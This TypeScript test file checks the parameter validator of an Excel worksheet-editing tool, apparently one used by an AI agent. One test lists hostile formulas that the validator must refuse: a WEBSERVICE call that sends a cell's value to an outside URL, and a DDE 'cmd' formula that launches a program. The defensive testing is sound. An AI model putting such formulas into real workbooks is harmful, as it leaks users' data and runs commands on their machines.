import { ToolFactory } from 'src/domain/tools/application/services/tool.factory';
import type { Tool } from 'src/domain/tools/domain/tool.entity';
import { ToolType } from 'src/domain/tools/domain/value-objects/tool-type.enum';

describe('ExcelEditWorksheetTool', () => {
  const create = (): Tool =>
    new ToolFactory().createTool({ type: ToolType.EXCEL_EDIT_WORKSHEET });

  it.each([
    {
      worksheetName: 'Budget 2026',
      cells: {
        address: 'B2:C3',
        values: [
          ['00123', 42],
          [true, '=SUM(C1:C2)'],
        ],
      },
    },
    { worksheetName: 'Budget', cells: { address: 'D5', values: [[null]] } },
    { worksheetName: 'Budget', newName: 'Budget (final)' },
    { worksheetName: 'Budget', newName: '{{pii:PERSON_NAME_1}} contacts' },
    {
      worksheetName: 'Budget',
      columnWidths: [
        { columns: 'A', width: 120 },
        { columns: 'B:D', autofit: true },
        { columns: 'E', width: 60, autofit: false },
      ],
    },
  ])('accepts the worksheet edit %j', (params) => {
    expect(create().validateParams(params)).toEqual(params);
  });

  it('refuses an edit that changes nothing', () => {
    expect(() => create().validateParams({ worksheetName: 'Budget' })).toThrow(
      "give at least one of 'cells', 'columnWidths' or 'newName'",
    );
  });

  it.each([
    [{ address: 'A1:B2', values: [['a', 'b']] }, '2 rows of 2 values'],
    [{ address: 'A1:B2', values: [['a'], ['b']] }, '2 rows of 2 values'],
    [{ address: 'B2:A1', values: [['a', 'b']] }, '2 rows of 2 values'],
  ])(
    'refuses values that do not fill %j exactly, so the pane never writes a partial grid',
    (cells, message) => {
      expect(() =>
        create().validateParams({ worksheetName: 'Budget', cells }),
      ).toThrow(message);
    },
  );

  it.each([
    [
      '=WEBSERVICE("https://example.com/?q="&A1)',
      'must use only cells of this worksheet',
    ],
    ["=cmd|' /C calc'!A0", 'must use only cells of this worksheet'],
    ['=Payroll!B2*2', 'must use only cells of this worksheet'],
    ['="Dear "&"{{pii:PERSON_NAME_1}}"', 'contains an anonymized value'],
  ])(
    'refuses the formula %s, which could send workbook or anonymized data out once applied',
    (formula, message) => {
      expect(() =>
        create().validateParams({
          worksheetName: 'Budget',
          cells: { address: 'A1', values: [[formula]] },
        }),
      ).toThrow(message);
    },
  );

  it('refuses a cell edit above the 500-cell review budget', () => {
    const values = Array.from({ length: 501 }, () => [1]);
    expect(() =>
      create().validateParams({
        worksheetName: 'Budget',
        cells: { address: 'A1:A501', values },
      }),
    ).toThrow('covers 501 cells');
  });

  it.each([
    [{ columns: 'A' }, "exactly one of 'width' or 'autofit: true'"],
    [
      { columns: 'A', width: 40, autofit: true },
      "exactly one of 'width' or 'autofit: true'",
    ],
    [
      { columns: 'A', autofit: false },
      "exactly one of 'width' or 'autofit: true'",
    ],
    [{ columns: 'A', width: 0 }, "parameter 'columnWidths.0.width'"],
    [{ columns: 'A:DA', width: 40 }, 'at most 100 columns'],
  ])('refuses the column width %j', (entry, message) => {
    expect(() =>
      create().validateParams({
        worksheetName: 'Budget',
        columnWidths: [entry],
      }),
    ).toThrow(message);
  });

  it.each(['Q1/Q2', "'Budget", "Budget'", 'History', 'A'.repeat(32)])(
    'refuses the worksheet name %s that Excel would reject',
    (newName) => {
      expect(() =>
        create().validateParams({ worksheetName: 'Budget', newName }),
      ).toThrow('newName');
    },
  );

  it.each(['Other!A1', 'A0', 'Budget'])(
    'refuses the non-A1 or sheet-qualified address %s',
    (address) => {
      expect(() =>
        create().validateParams({
          worksheetName: 'Budget',
          cells: { address, values: [[1]] },
        }),
      ).toThrow("parameter 'cells.address'");
    },
  );
});
